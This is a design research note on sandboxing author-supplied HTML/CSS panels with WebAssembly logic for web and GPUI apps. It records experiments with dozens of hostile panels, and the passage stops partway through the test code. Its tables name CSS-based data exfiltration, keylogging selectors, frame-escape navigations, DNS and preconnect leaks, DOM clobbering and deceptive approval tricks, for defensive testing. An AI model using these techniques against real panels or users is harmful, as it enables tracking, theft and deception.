# Research: thread panels on the web and in a GPUI app

Everything researched and found on 2026-11-06 about letting threads ship their own screens, with no
author JavaScript, on more than one interface. **Nothing here is built.** It is the evidence to build
on when the last phase of [the build plan](build-plan.md) starts.

| Where | What it owns |
|---|---|
| This file | what we researched, what we tried, what happened, what we got wrong |
| [Thread UI plan](../docs/project/thread-ui-plan.mdx) | the design, the allow-list, every hostile row and the steps U0 to U7 |
| [UI panels](../docs/reference/threads/panels.mdx) | what thread authors will get |
| [Build plan](build-plan.md) | when: the last phase, after 5.2 |

## 1. What we set out to do

The idea: Agentix gets several interfaces, React on the web and GPUI for a dedicated app, plus
extensions. Unlike Zed, extensions aren't locked to the native toolkit, because a web interface exists
too. Extensions are HTML and CSS, with a WebAssembly backend for logic that doesn't change the UI's
structure.

### What was decided, by whom

| Decision | By |
|---|---|
| Interfaces: React on the web, GPUI for the dedicated app | you |
| Panels are not tied to GPUI | you |
| No JavaScript from authors on any interface | you |
| Panel logic is WebAssembly beside the UI, not only the thread on the host | you |
| The web draws with the browser. **Not** Blitz on the web: it isn't a great idea | you |
| Small visual differences are acceptable: the author has eyes and agents to fix them | you |
| Plan against hostile actions, including through CSS | you |
| This is the last phase of the build plan | you |
| An API, not a framework: one small contract with a runtime per interface | recommended, accepted |
| A frame that allows only one hashed script of ours | recommended, accepted |
| Host alone runs the check; interfaces only draw what it serves | recommended in the plan, open to review |

## 2. How the thinking moved

1. **First reading:** I took "WASM backend" to mean logic on the thread, on the host, and recommended no
   runtime in the interface. You meant logic **beside the UI**. The two turned out to fit together: the
   WASM reaches the thread through the app.
2. **"Blitz and GPUI are just Rust packages."** You were right. I had called embedding a real risk. Blitz is
   modular and its window shell is optional, so nothing blocks it; it is wiring work.
3. **Parity:** I proposed a test gate comparing layout across renderers, and found Blitz can run in browsers.
   You set rendering aside: no Blitz on the web, and small differences are fine. The real question became
   how logic crosses from the UI to WASM when one side has JS and the other doesn't.
4. **The answer:** don't remove JS from the browser. Remove it from what the panel can touch, and make JS
   our implementation detail on the web, doing the job Rust does in GPUI.
5. **Testing changed the design twice:** Safari killed the first frame design, and hostile panels found an
   escape that the policy alone doesn't stop.

## 3. Prior art and facts

### Agentix before this

- `docs/reference/threads/panels.mdx` described panels as frames running the author's JavaScript, like VS Code webviews.
  A GPUI app has no browser, so that design would need a webview embedded in it.
- agentixverse's `gecko-paper-dex` `ui/` is the untouched Vite starter. The previous app's dashboard only
  had a placeholder, with `native` and `thread` widget kinds and sizes `sm`, `md`, `lg`.
- `ui` is already allowed in `agx.json` (`host-old/src/threads/manifest.ts`), with its contents unchecked
  (`z.record`).
- `app/` is React 19 with TanStack Router and Start, on Vite.
- Threads already run in workerd, which runs WebAssembly: `cel_wasm` does.

### Zed

- Zed extensions are Rust compiled to WebAssembly, in a sandboxed Wasmtime host. Zed's contributor docs
  list language servers, themes and slash commands as what they provide, with no panels.
- [RFC #53403](https://github.com/zed-industries/zed/discussions/53403) proposes letting extensions draw.
  It says putting GPUI code directly into the main process eliminates Zed's security model, and lists
  WebView and React-like DSL alternatives. It is a proposal, not shipped.
- [Discussion #6679](https://github.com/zed-industries/zed/discussions/6679), older, says extensions will
  need a custom UI framework or GPUI rewritten.
- **Not verified:** whether a recent Zed release added a panel API. The evidence is indirect.

### Blitz

[Repository](https://github.com/DioxusLabs/blitz), read 2026-11-06.

- **Status:** its README says **beta**, usable by early adopters on the bleeding edge. The
  [lib.rs page](https://lib.rs/crates/blitz-html) for `0.3.0-alpha.4` (May 2026) still says pre-alpha and
  not recommended. The README is the newer word, and "pre-alpha" was my earlier error.
- **Goals:** render HTML and CSS, not the whole browser. Extra features opt-in. Custom widgets are a goal.
- **No script:** `<script>` is listed as not supported.
- **Packages:**
  - `blitz-dom`: style resolution (Stylo), layout (Taffy), text (Parley), event handling. No parsing,
    rendering or system integration.
  - `blitz-html`: parsing (html5ever).
  - `blitz-paint`: turns a DOM tree into `anyrender` draw commands.
  - `anyrender`: 2D drawing abstraction, in its own repository. Backends seen: `anyrender_vello` (WGPU),
    `anyrender_vello_cpu`, `anyrender_vello_hybrid`, a Skia backend.
  - `blitz-net`: optional networking. **Not linking it leaves Blitz with nothing to fetch with.**
  - `blitz-shell`: the Winit window and event loop, AccessKit, Muda. Optional, and the part GPUI replaces.
  - `blitz-test-harness`: headless test harness, `publish = false`.
- **In browsers:** [HOWTO_WASM.md](https://github.com/DioxusLabs/blitz/blob/main/HOWTO_WASM.md) says Blitz
  runs on `wasm32-unknown-unknown` via trunk, with `anyrender_vello_hybrid` on WebGL and bundled fonts.
  Issue #897 reports SVG text blank where system fonts are missing.
- **Effects can depend on the backend:** the status page says `filter` and `backdrop-filter` are supported
  with particular backends. That's one reason they are refused.

[Status pages](https://blitz.is/status/css), 2026-11-06. Counted by searching the page's marks, so treat
them as approximate:

| Page | Supported | Partial | In progress | Not supported |
|---|---|---|---|---|
| CSS | 133 | 7 | 2 | 112 |
| Elements | 36 | 1 | 0 | 26 |
| Events | 34 | 0 | 0 | 31 |

| Group | Supported | Not supported or limited |
|---|---|---|
| **Display, position** | inline, block, inline-block, flex, grid, absolute, fixed, `z-index`, `box-sizing` | subgrid; `display: table` partial, emulated with grid; `sticky` in progress |
| **Overflow** | visible, clip, hidden, scroll | **`overflow: auto`** |
| **Text** | `letter-spacing`, `word-break`, `font-variant-numeric`, `@font-face` (family name can't be overridden yet) | `text-overflow` in progress, `line-clamp`, `text-shadow`, `hyphens`, `font-kerning`, `direction` and `writing-mode` partial, `unicode-bidi` |
| **Effects** | `box-shadow`, `border-radius`, `outline`, 2D `transform`, `transform-origin`, `scale` | 3D transforms, `mix-blend-mode`, `border-image`, `filter` and `backdrop-filter` partial |
| **Head** | `title`, `style`, `link` (stylesheet, icon) | **`meta`, `base`** |
| **Images** | `img src` | `srcset`, `picture`; `svg` partial: static, limited CSS, no filters |
| **Interactive** | `a`, `details`, `summary` | `dialog` |
| **Forms** | hidden, `label`, `button`, submit, text, `textarea`, radio, checkbox, file | **`type=password`**, email, url, reset, **`select`**, color, `output`, **`meter`**, **`progress`** |
| **Embedded** | `canvas` (a proprietary WGPU texture API), `iframe` | `video`, `audio`, `map`, `math`, `embed`, `object`, `fencedframe` |
| **Tables** | `table`, `tr`, `th`, `td`, `thead`, `tbody` | `tfoot`, `col`, `colgroup`, `caption` |
| **Mouse, pointer, touch** | all mouse events, pointer events (one primary pointer), touch, wheel, scroll | `scrollend`, `pointerrawupdate`, drag and drop |
| **Keyboard, focus** | `keydown`, `keyup`, `keypress`, focus, blur | composition events |
| **Form events** | `input`, `submit` | **`change`**, `beforeinput`, `select`, `reset`, `invalid`, clipboard |
| **Page** | — | every observer, `load`, `resize`, `DOMContentLoaded` |

Consequences: use `input`, not `change`; `overflow: scroll`, not `auto`; `<select>`, `<progress>` and
password fields can't be assumed; `position: fixed`, `a` and `iframe` work in Blitz but must be refused.
Animation status wasn't captured: my search of that section came back empty.

### GPUI

Read from [Zed's source](https://github.com/zed-industries/zed/blob/main/crates/gpui/src/window.rs),
`crates/gpui`:

- `Window` has `paint_image`, `paint_surface`, `paint_quad`, `paint_path`, `paint_glyph`, `paint_svg`,
  `paint_layer`, and input hooks `on_mouse_event`, `on_key_event`.
- Elements: `div`, `canvas`, `img`, `list`, `uniform_list`, `surface`, `svg`, `text`, `anchored`,
  `deferred`, `animation`.
- It depends on `taffy`, the same layout engine as Blitz, and on `resvg` and `usvg`.

### Blitz inside GPUI: permutations

No source shows anyone doing it, and **it has not been compiled**. Nothing found blocks it.

| Way | How | Cost |
|---|---|---|
| Pixels | `blitz-dom` + `blitz-paint` → CPU `anyrender` → `paint_image` | Simplest. Redraws only when data changes |
| Draw commands | a custom `anyrender` backend calling GPUI's `paint_quad`, `paint_path`, `paint_glyph` | Sharper, more work |
| Skip Blitz | translate the allowed tags directly into GPUI `div`s, since both use Taffy | No Stylo or Blitz dependency, but we own a small CSS mapping |

Input: `on_mouse_event` and `on_key_event` forwarded to `blitz-dom`. Accessibility: `blitz-dom` has an
AccessKit feature; GPUI's side wasn't examined.

## 4. Permutations

### What draws panels

| Option | For | Against | Verdict |
|---|---|---|---|
| Browser on web, Blitz in GPUI | small, native text and accessibility on the web | visual differences | **Chosen** |
| Blitz everywhere, as WASM on WebGL | same layout code | download size unmeasured, canvas limits per page, likely harder text selection and screen readers | **Rejected by you** |
| A JSON widget schema, no HTML | no CSS attacks | every widget built twice; authors lose layout | Not pursued |
| GPUI-only extensions | one renderer | no web | Rejected: the reason for this idea |

### Where logic runs

| Option | Works? | Finding |
|---|---|---|
| The panel talks to the server through forms and links | No, not alone | Updates only on a click, needs network and a credential in the panel. The test also showed forms and links are how a panel escapes |
| Only the thread on the host | Yes | One runtime, and a local round trip. Can't react instantly without crossing to the host |
| WASM beside the panel | Yes | Instant local work and same file everywhere, at the cost of a second sandbox on two runtimes |
| **Both, on one contract** | Yes | **Chosen.** A panel with no WASM reads data directly; WASM is optional and adds no redesign |

### Framework or API

**An API.** The boundary is one call in and one call out, so each runtime took 25 to 35 lines in the test.
A framework would put code in the panel, which is what we're removing. An author kit can come later as
helper libraries.

- **Why plain modules:** every language compiles to them and the same file ran everywhere.
- **Not examined:** the WebAssembly Component Model and Extism, both of which could replace the hand-written
  boundary. Worth a look in U6, against the 60 lines this one needs.

### How events get out with no panel JS

Result of Experiment 1. **A was my recommendation before testing, and Safari killed it.**

| Design | Chrome | Firefox | Safari | Isolation | Verdict |
|---|---|---|---|---|---|
| A: `sandbox="allow-same-origin"`, no scripts; the app listens from outside | works | works | **no events arrive** | strong | Out |
| B: `sandbox="allow-scripts"`, opaque origin; CSP allows only one hashed script | works | works | works | strong: panel can't reach the app | **Chosen** |
| C: no frame, shadow DOM in the app's page | works | works | works | weaker: relies on cleaning and app-wide CSP, and the panel shares the app's process and page | Fallback |

Design B means "no JS in the iframe" is really "no JS from the author". One script of ours, about 1 KB, is
in the frame, pinned by hash.

## 5. Experiment 1: the crossing

**Question:** can one WASM file serve both worlds, with no panel JS?

**Setup:** panel logic in `no_std` Rust compiled to `wasm32-unknown-unknown` with rustc 1.96.1, 4,485 bytes.
Web host in a Worker. Native host in Rust on `wasmi` 0.40 (first build about 37 s). Code in Appendix A.

**Input:** `{"data":{"price":"3000"}}`, then `{"event":"size","value":"2"}`, then `{"event":"buy"}`.

| Host | Output |
|---|---|
| Native Rust, `wasmi` | `{"set_data":{"total":"0"}}`, `{"set_data":{"total":"6000"}}`, `{"ask":"trade","side":"long","size":"2"}` |
| Chromium 152 (Claude's browser pane) | identical, all three designs |
| Firefox Developer Edition 142 | identical, all three designs |
| Safari 18.2 | identical in B and C. **A: only the first message, because no event reached the app** |

- A real keyboard in Chromium on design B typed into the size field, and the total updated: `25 × 3000 = 75000`.
- Sizes in the test: script in the frame 1,091 bytes, Worker 671 bytes.

**Limits of this test:**
- Firefox and Safari got simulated events, not real input.
- Headless Chrome failed in this first run with `--dump-dom` and `--virtual-time-budget`. It worked in
  Experiment 2 without them.
- `read`, `subscribe`, and time and memory limits weren't built.
- The native host isn't wired to Blitz or GPUI events.
- `javascript:` link click: the server stopped before its result could be read. Experiment 2 covered it.

## 6. Experiment 2: hostile panels

**Question:** what gets past design B's browser defences?

**Setup:** 38 hostile panels, each in a fresh frame, with a local server recording every request. Code in
Appendix B.

- **Policy on:** `default-src 'none'; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'; script-src '<hash>'`.
- **Guard:** `frame-src 'none'` on the app's page, on or off.
- **Control:** policy replaced by `style-src 'unsafe-inline'; script-src '<hash>'`, to see which attacks fire
  when the policy is gone.
- **Browsers:** Google Chrome 156 headless, Chromium 152 in the pane, Firefox Developer Edition 142 headless,
  Safari 18.2 in a background tab.

**Important:** the host's check doesn't exist yet, so these panels went straight to the browser. This
tested the **second lock only**, the browser's rules. The check is the first lock, and U0 builds and tests it.

### Run outcomes

| Run | Result |
|---|---|
| Chrome, guard on | **no requests from any panel** |
| Firefox, guard on | **no requests from any panel** |
| Safari, guard on | **no requests from any panel** |
| Pane Chromium, guard on or off | no requests from any panel. Guard off here disagrees with Google Chrome, cause not investigated: the pane may restrict navigation itself, so **don't use the pane as evidence for this** |
| Chrome, guard off | **`meta-refresh` and `link-click` escaped, and the remote page's script ran** |
| Firefox, guard off | **the same two escaped, and the script ran** |
| Safari, guard off | **never finished, twice.** Whether Safari has the escape is unknown. A background tab may be why |
| Safari, control | stopped partway, after `link-preload`, with 10 requests |

### Every case

"Fired in control" means the attack sent a request with the policy removed, so its block means something.
A blank means the control can't speak for it, usually because the control still had a script hash, a
`style-src`, or sandbox limits. For those, U0 needs a control with that one defence removed.

| Case | Attack | Policy on | Fired in control |
|---|---|---|---|
| `css-background` | `background: url()` | blocked | Chrome, Firefox, Safari |
| `css-attr-selector` | `input[value^=a] { background: url() }` | blocked | Chrome, Firefox, Safari |
| `css-import` | `@import url()` | blocked | |
| `css-font-face` | remote `@font-face` | blocked | Chrome, Firefox, Safari |
| `css-image-set` | `image-set(url() 1x)` | blocked | Chrome, Firefox, Safari |
| `css-cursor` | `cursor: url()` | blocked | Chrome, Firefox, Safari |
| `css-list-style` | `list-style-image: url()` | blocked | Chrome, Firefox, Safari |
| `css-border-image` | `border-image: url()` | blocked | Chrome, Firefox, Safari |
| `css-mask` | `mask-image: url()` | blocked | Chrome, Firefox, Safari |
| `css-content` | `::before { content: url() }` | blocked | Chrome, Firefox, Safari |
| `css-filter` | `filter: url()` | blocked | |
| `link-stylesheet` | `<link rel=stylesheet>` | blocked | |
| `link-prefetch` | `<link rel=prefetch>` | blocked | Chrome, Firefox |
| `link-preload` | `<link rel=preload as=image>` | blocked | Chrome, Firefox, Safari |
| `img` | `<img src>` | blocked | Chrome, Firefox |
| `video-poster` | `<video poster>` | blocked | Chrome, Firefox |
| `audio` | `<audio autoplay src>` | blocked | Chrome, Firefox |
| `object` | `<object data>` | blocked | Chrome, Firefox |
| `embed` | `<embed src>` | blocked | Chrome, Firefox |
| `nested-frame-remote` | `<iframe src>` to a remote page | blocked | Chrome, Firefox, and its script ran |
| `nested-srcdoc-script` | `<iframe srcdoc>` with a script | blocked | |
| `svg-script` | `<svg><script>` | blocked | |
| `svg-onload` | `<svg onload>` | blocked | |
| `svg-animate` | `<animate onbegin>` | blocked | |
| `svg-image` | `<svg><image href>` | blocked | Chrome, Firefox |
| `svg-use` | `<svg><use href>` | blocked | |
| `foreignobject` | `<foreignObject><img onerror>` | blocked | |
| `inline-handler` | `<img onerror>` | blocked | |
| `second-script-tag` | a panel's own `<script>` | blocked | |
| `meta-refresh` | `<meta http-equiv=refresh>` to a remote page | **escapes without the guard** | Chrome, Firefox, and its script ran |
| `meta-csp-loosen` | a second, looser `<meta>` policy | blocked | |
| `base-href` | `<base>`, then a relative link | blocked | two hits from control runs, not tied to a browser in the log |
| `link-click` | a click on `<a href>` to a remote page | **escapes without the guard** | Chrome, Firefox, and its script ran |
| `link-ping` | `<a ping>` | blocked | Chrome |
| `link-blank` | `target=_blank` | blocked | |
| `js-url` | `javascript:` link | blocked | |
| `form-get` | `<form action>` | blocked | |
| `form-self-post` | `<form method=post>` | blocked | |

Forms didn't fire in the control because the sandbox has no `allow-forms`, a further lock.

### The escape

A security policy doesn't govern where a frame navigates. The moved frame loses the policy, keeps
`allow-scripts`, and has full network access, so it is a remote page with JavaScript. `frame-src 'none'` on
the app's own page stops it, and `srcdoc` frames still load under it, which the guarded runs prove.

A frame's second `load` is a signal: Chrome and Safari fired it even when the move was blocked. Firefox
fired none when guarded. The app can remove any frame that loads twice, but Firefox's blocked move leaves no
signal, so it can't be the only defence. `link-ping` and `base-href` also caused a second load, so a panel
with `href="#"` reloads its own frame: another reason `a` is refused.

### Breaking our script

Panel: `<img name=querySelectorAll><img name=getElementById><form id=go data-on-click=buy><input name=closest><input name=getAttribute><input name=click></form><span data-bind=total>-</span>`.

| Script | Chrome | Firefox | Safari |
|---|---|---|---|
| Plain: `document.querySelectorAll`, `e.target.closest`, `getAttribute` | no data, no event | no data, no event | no data, no event |
| Hardened: calls saved from prototypes first, script first in the frame | data shown, event sent | same | same |

**The script in Experiment 1 was the plain one.** The hardened one is in Appendix B and is the starting point.

### Other measurements

| Test | Result | How far to trust it |
|---|---|---|
| App input keeps focus against a panel's `autofocus` | not stolen, in every run | **Inconclusive:** headless or background windows may not have focus to steal. U0 repeats it in a focused window. The check refuses `autofocus` anyway |
| 12,000-row panel with `:has`, blur, big shadows and a 10 ms animation: worst freeze of the app, guard on | Chrome 6 ms, Firefox 125 ms, Safari 375 ms, pane 14 ms | Weak: one try, and Chrome likely runs the frame elsewhere. Blitz is untested. U0 tries harder |

## 6b. Experiment 3: U0, the real hostile run

**Date:** 2026-11-06. **Question:** does any hostile panel reach a network, the app or a secret? Code in Appendix C.

**Result: the design stands.** The check refused all 136 hostile inputs. In the guarded frame one attack of 78 still worked, `preconnect`. Controls proved the attacks real, except the list below. Two things changed: frame hosting (decision J) and a set of small fixes.

**Scope, and what it isn't:**

- **Browsers:** Google Chrome 156 and Firefox Developer Edition 142, both headless, with real input over CDP and WebDriver BiDi. Nothing was downloaded: the parsers came from Bun's local cache.
- **WebKit left out.** Asked to approve the Playwright download, the user said: "skip webkit simply work with what we have no need to stress webkit infact few people use webkit so yeah use the app in that case or disable safety". I took "use the app" as the instruction and did not disable any defence. What that means for Safari users is decision K.
- **Throwaway:** the check, script and runtime are in the scratch folder and Appendix C, not in the host. This run was told not to touch `host-old/`, `packages/`, `threads/` or `app/`.
- **Not run:** real autofill, drag, clipboard, the real approval screen, real host routes, Blitz.
- **Noise:** another session's test suite loaded the machine for part of these runs, with load averages up to 118. The attack results repeat cleanly; treat the timing numbers as rough.

### How each attack ran

1. **Check:** must refuse it.
2. **Guarded:** straight into the frame, skipping the check, to test the browser's lock. Evidence is any server request, any raw TCP connection, a `postMessage` from the attack's own script (a policy can't block that channel), or the top window moving.
3. **All defences removed:** must fire, or the block proves nothing.
4. **One defence removed at a time,** where there are several: shows which locks stand alone.

### Results

| Attack set | Chrome | Firefox |
|---|---|---|
| Check, 136 hostile inputs | all refused | same, it runs on the host |
| Guarded frame, 78 attacks | 77 held; `preconnect` connected | same |
| Own host name, 78 attacks | 77 held; `preconnect` connected | same |
| Good panel: data, state, list clip, click, typing | works | works |
| Re-parse: 400,050 checks across strict and loose parsing | no accepted panel unstable | host-only |
| Browser tree against host tree, 1,313 samples | 0 differ | 0 differ |

**Controls that never fired,** so the guarded block says nothing about the browser; the check refuses them all:

| Case | Where | Likely why |
|---|---|---|
| `css-filter`, `link-icon`, `track`, `svg-use`, `meta-refresh-js`, `js-link`, `js-object` | both | the browser won't do it in this setup |
| `css-comment-url` | both | `u/**/rl()` isn't valid CSS, so it's no attack |
| `css-clip-path`, `a-ping`, `autofocus-onfocus`, `js-iframe` | Firefox | pings are off by default; others not investigated |

**Single locks:** with `<a download>`, the missing `allow-downloads` didn't stop the request; only `frame-src` did. In Firefox, `object` and `embed` fired with only `default-src` removed, so `frame-src` doesn't back it up there.

**Inherited policy:** an inline `srcdoc` frame inherits the app's `frame-src 'none'`, so a nested frame needs it removed as well to fire. My first controls missed that.

### The network leak the policy can't stop

| In the guarded frame | Chrome | Firefox |
|---|---|---|
| `preconnect` | TCP connection opened | TCP connection opened |
| `dns-prefetch` | name looked up (net log, `is_speculative: true`) | name appears in the resolver log |
| `dns-prefetch` after `x-dns-prefetch-control: off` | still looked up | not looked up |

The check is the only lock here. A panel has no script, so the host name is fixed at release: it can tell its server that you opened the panel, and your address. It can't carry anything you typed. A `data-state` value can't reach it either, because CSS can't name an address and `link` is refused.

### Freezing the app, and the fix

Worst stall of the app's own timer, five tries each, after loads had eased:

| Panel, all accepted by the check | Chrome median / worst | Firefox median / worst |
|---|---|---|
| Benign | 5 / 6 ms | 12 / 16 ms |
| At the limits: depth 60, 4,800 nodes, 3 shadows of 64 px, round corners | 6 / 7 ms | 22 / 849 ms |
| Depth 60, one 16 px shadow | 6 / 12 ms | 42 / **1,095 ms** |
| Depth 60, no shadows | 6 / 14 ms | 512 / 738 ms |
| Depth 16, 3 shadows | 6 / 9 ms | 28 / 693 ms |
| Depth 4, 3 shadows | 6 / 17 ms | 377 / 652 ms |
| Depth 60, 3 shadows, 1,000 nodes | 6 / 7 ms | 19 / 221 ms |
| **At the limits, on its own host name** | 7 / 10 ms | **8 / 19 ms** |

The refused 12,000-row panel stalled Firefox for at most 191 ms in the first run, so accepted panels can be worse than refused ones. Tighter limits didn't solve it. A frame from another site did, presumably because Firefox gives it its own process, though I didn't confirm the process. The same frame on another site held every attack, and a good panel still showed data and took clicks.

**What that hosting costs:** the app's `frame-src` becomes `<panel host>/panel/` rather than `'none'`. Tested: moving to another path on that host was blocked, and moving to another panel's page was allowed, with a second load in both browsers. `localhost` against `127.0.0.1` gave two sites here. A real install needs its own decision on the two names.

### Rig mistakes, so nobody repeats them

- **Popups stole focus.** A control that opened a window sent later clicks nowhere and throttled timers, which made later controls look dead. Close extra windows after each popup control.
- **`+` in a query string decodes to a space,** which lost the evidence for every control with several defences removed, until I fixed it.
- **A GET form drops the query string,** so the run's name was lost from the server's record. The attack's own message still showed it.
- **Firefox's BiDi clicks don't reach a frame in another process** when aimed at the top page. They do when aimed at the frame's own context. Without this, a cross-site frame looks click-proof.
- **Firefox writes `dns.log.moz_log`,** with a suffix and one file per process.
- **Firefox needs `focusmanager.testmode`** to behave focused when headless, and `document.hasFocus()` still says false.

## 7. Hostile actions considered

Full rows and defences are in [the plan](../docs/project/thread-ui-plan.mdx#hostile-panels). This is the
reasoning: why each family matters, and which are unproven.

- **Stealing through CSS:** anything that loads a file can send a message, so CSS becomes a keylogger with no
  script: one request per guessed letter. `unicode-range` on a remote font reveals which characters appear.
- **Network without a logged request:** `dns-prefetch`, `preconnect`. Policy coverage is doubtful. **Not tested:**
  a request log can't see them, and U0 has to watch DNS.
- **Leaving the frame:** see above. The only family that actually broke through.
- **Running code:** parsers differ, and markup can change meaning when parsed twice (`noscript`, `svg` with
  `style`, `template`). So the host writes the panel out from its parsed form and tests the result re-parses to
  the same tree. **Not tested.** Candidate parsers: `parse5` and `css-tree`, not yet evaluated.
- **Bound values:** text only, never HTML, and no data into attributes except `data-state`, so a price can't
  become a script or a style.
- **Breaking our script:** DOM clobbering, tested above. Inherited keys such as `constructor` and `__proto__`
  when reading data: the hardened script uses `Object.hasOwn`, but the test panel never bound one, so **this
  isn't tested.** Also a forged event (`isTrusted` isn't checked yet) and a second port.
- **Misleading you:** the family a filter can't end, because CSS draws anything in its own rectangle and a thread
  can send false data anyway:
  - fake approvals;
  - invisible or moving buttons;
  - `font-size: 0` and `color: transparent` over a real value;
  - `::before` with a false number;
  - a font drawing `1` as `9`;
  - bidi reversal of text and addresses;
  - hidden text in a copied wallet address;
  - a burst of asks to wear you down, or a button placed where the approval's Approve appears, for a double click.

  So the rule: nothing a panel shows counts, and only the app's screen does.
- **Taking secrets:** autofill and password managers filling hidden inputs; `autofocus` stealing keystrokes;
  `contenteditable`, drag and drop, clipboard. Hence an app-drawn secret field outside the panel.
- **What no check stops:** a plain text box asking for a seed phrase; a thread sending what you type to its own
  hosts; false prices. Panels hold no authority, and install, trust and the scan cover the thread.
- **Freezing:** huge files, deep nesting, slow selectors, big blurs, endless animation, huge lists, floods of
  `set_data`.
- **Bad WASM:** extra imports, endless loops (browsers have no fuel, so a time limit on both: kill the Worker on
  web, epoch or fuel in Rust), memory growth, size, malformed messages, crash loops.
- **Across panels:** one frame, Worker and port per panel; no routing between panels.
- **Native only:** a bug in Blitz or Stylo runs in the app's process, unlike a browser's sandbox. U0b decides
  whether Blitz gets its own process, and fuzzes it.
- **Parity:** the same messages must produce the same events and asks everywhere. Time limits differ in kind
  between runtimes, which is why they're wall-clock, not fuel.

## 8. Everything still unknown

| Unknown | Step |
|---|---|
| Blitz and GPUI compiled together, with real input, at what cost | U0b |
| Whether slow layout in Blitz can be interrupted, or needs its own process | U0b |
| Blitz or Stylo crash behaviour on hostile input | U0b |
| Accessibility through GPUI | U0b |
| All of WebKit: the Safari escape without the guard, real input, and every U0 row | left out of U0 by the user; decision K |
| Real autofill, drag and clipboard | not run in U0 |
| Why Firefox's cross-site frame stops the freeze: a separate process is my guess | not confirmed |
| Two host names on a real install | decision J |
| Pane Chromium disagreeing with Chrome on the escape | only if it matters |
| `read`, `subscribe`, the time and memory limits | U2, U6 |
| Component Model or Extism against the hand-written boundary | U6 |
| Are the starting limits sensible | U2, U6 |
| Links, images, charts, animation, author kit, dev mode | [yours to decide](../docs/project/thread-ui-plan.mdx#yours-to-decide) |

U0 ran without Playwright: the user declined WebKit, so nothing was downloaded. See section 6b. Everything else this table listed for U0 is answered there.

## 9. What I got wrong along the way

| I said | What's true |
|---|---|
| Blitz is pre-alpha, not ready to build on | Its README says beta. I had read an older description |
| Embedding Blitz in GPUI is a real risk | Nothing blocks it. It's untested wiring work |
| Keep logic on the host only, no runtime in the interface | WASM beside the UI fits the same contract, and it is what you asked for |
| A no-scripts frame with the app listening from outside | Fails in Safari |
| Blitz's parity needs a visual gate | You accepted small differences. The allow-list stays for safety, and parity tests cover behaviour |
| "We ship the fonts" | The app ships them. Authors can't, because a font can redraw digits |
| The Experiment 1 script was fine to build on | A panel's markup broke it |

## 10. Sources

Read 2026-11-06.

- [Blitz repository and README](https://github.com/DioxusLabs/blitz)
- [Blitz status: CSS](https://blitz.is/status/css), [elements](https://blitz.is/status/elements), [events](https://blitz.is/status/events)
- [Blitz WASM guide](https://github.com/DioxusLabs/blitz/blob/main/HOWTO_WASM.md)
- [Blitz test harness](https://github.com/DioxusLabs/blitz/tree/main/packages/blitz-test-harness)
- [Blitz issue 897, SVG text and fonts](https://github.com/DioxusLabs/blitz/issues/897)
- [blitz-html on lib.rs](https://lib.rs/crates/blitz-html)
- [AnyRender](https://github.com/dioxuslabs/anyrender)
- [GPUI `window.rs`](https://github.com/zed-industries/zed/blob/main/crates/gpui/src/window.rs), and `crates/gpui/src/elements`, `crates/gpui/Cargo.toml` beside it
- [Zed RFC: Visual Extension API](https://github.com/zed-industries/zed/discussions/53403)
- [Zed: GPUI2 and extensions](https://github.com/zed-industries/zed/discussions/6679)

## Appendices: the test code

Throwaway code, kept because the scratch folders it ran from won't last. It isn't production code. To rerun:
save the files in one folder and start `bun server.js`, which picks a port and writes it to `port`.

- **Experiment 1:** build `logic.rs` with
  `rustup run stable rustc -C opt-level=s -C panic=abort -C strip=symbols --target wasm32-unknown-unknown --crate-type=cdylib --edition=2021 -A warnings logic.rs -o logic.wasm`.
  Open `/a?v=A`, `/b?v=B&hash=<url-encoded /hash>`, `/c?v=C`. Read `/all`. For native, `cargo run --release -- logic.wasm` in `native/`.
- **Experiment 2:** open `/run?run=<name>&guard=1`, `guard=0`, or `guard=0&control=1`. Read `/all`.

## Appendix A: Experiment 1, the crossing

### logic.rs: the panel logic

```rust
// A panel's logic, as a thread author might write it. It knows nothing of the DOM, JS or Blitz:
// one message in, any number of messages out.
#![no_std]
use core::panic::PanicInfo;
#[panic_handler] fn panic(_: &PanicInfo) -> ! { core::arch::wasm32::unreachable() }
#[link(wasm_import_module = "agx")] extern "C" { fn send(ptr: *const u8, len: usize); }
static mut IN: [u8; 4096] = [0; 4096];
static mut OUT: [u8; 256] = [0; 256];
static mut PRICE: u64 = 0;
static mut SIZE: u64 = 0;
fn after(hay: &[u8], key: &[u8]) -> Option<u64> {
    let at = hay.windows(key.len()).position(|w| w == key)? + key.len();
    let mut n = 0u64; let mut seen = false;
    for b in &hay[at..] { if b.is_ascii_digit() { n = n * 10 + (*b - b'0') as u64; seen = true } else { break } }
    if seen { Some(n) } else { None }
}
fn has(hay: &[u8], key: &[u8]) -> bool { hay.windows(key.len()).any(|w| w == key) }
struct W { at: usize }
impl W {
    fn s(&mut self, t: &[u8]) { unsafe { let o = &mut *core::ptr::addr_of_mut!(OUT); o[self.at..self.at + t.len()].copy_from_slice(t); } self.at += t.len(); }
    fn n(&mut self, mut v: u64) { let mut d = [0u8; 20]; let mut i = 20; if v == 0 { i -= 1; d[i] = b'0' } while v > 0 { i -= 1; d[i] = b'0' + (v % 10) as u8; v /= 10 } self.s(&d[i..]); }
    fn out(&self) { unsafe { send(core::ptr::addr_of!(OUT) as *const u8, self.at) } }
}
#[no_mangle] pub extern "C" fn alloc(len: usize) -> *mut u8 { if len > 4096 { core::ptr::null_mut() } else { core::ptr::addr_of_mut!(IN) as *mut u8 } }
#[no_mangle] pub unsafe extern "C" fn receive(ptr: *const u8, len: usize) {
    let m = core::slice::from_raw_parts(ptr, len);
    if let Some(p) = after(m, b"\"price\":\"") { PRICE = p }
    if has(m, b"\"event\":\"size\"") { if let Some(s) = after(m, b"\"value\":\"") { SIZE = s } }
    if has(m, b"\"event\":\"buy\"") {
        let mut w = W { at: 0 }; w.s(b"{\"ask\":\"trade\",\"side\":\"long\",\"size\":\""); w.n(SIZE); w.s(b"\"}"); w.out();
        return;
    }
    let mut w = W { at: 0 }; w.s(b"{\"set_data\":{\"total\":\""); w.n(PRICE * SIZE); w.s(b"\"}}"); w.out();
}
```

### native/Cargo.toml

```toml
[package]
name = "native"
version = "0.0.0"
edition = "2021"
[dependencies]
wasmi = "0.40"
```

### native/src/main.rs: the native host

```rust
// What GPUI's side of the crossing would hold: load the same file, hand it the same one call.
use wasmi::*;
fn main() {
    let bytes = std::fs::read(std::env::args().nth(1).unwrap()).unwrap();
    let engine = Engine::default();
    let module = Module::new(&engine, &bytes[..]).unwrap();
    let mut store = Store::new(&engine, Vec::<String>::new());
    let mut linker = Linker::<Vec<String>>::new(&engine);
    linker.func_wrap("agx", "send", |mut c: Caller<'_, Vec<String>>, ptr: i32, len: i32| {
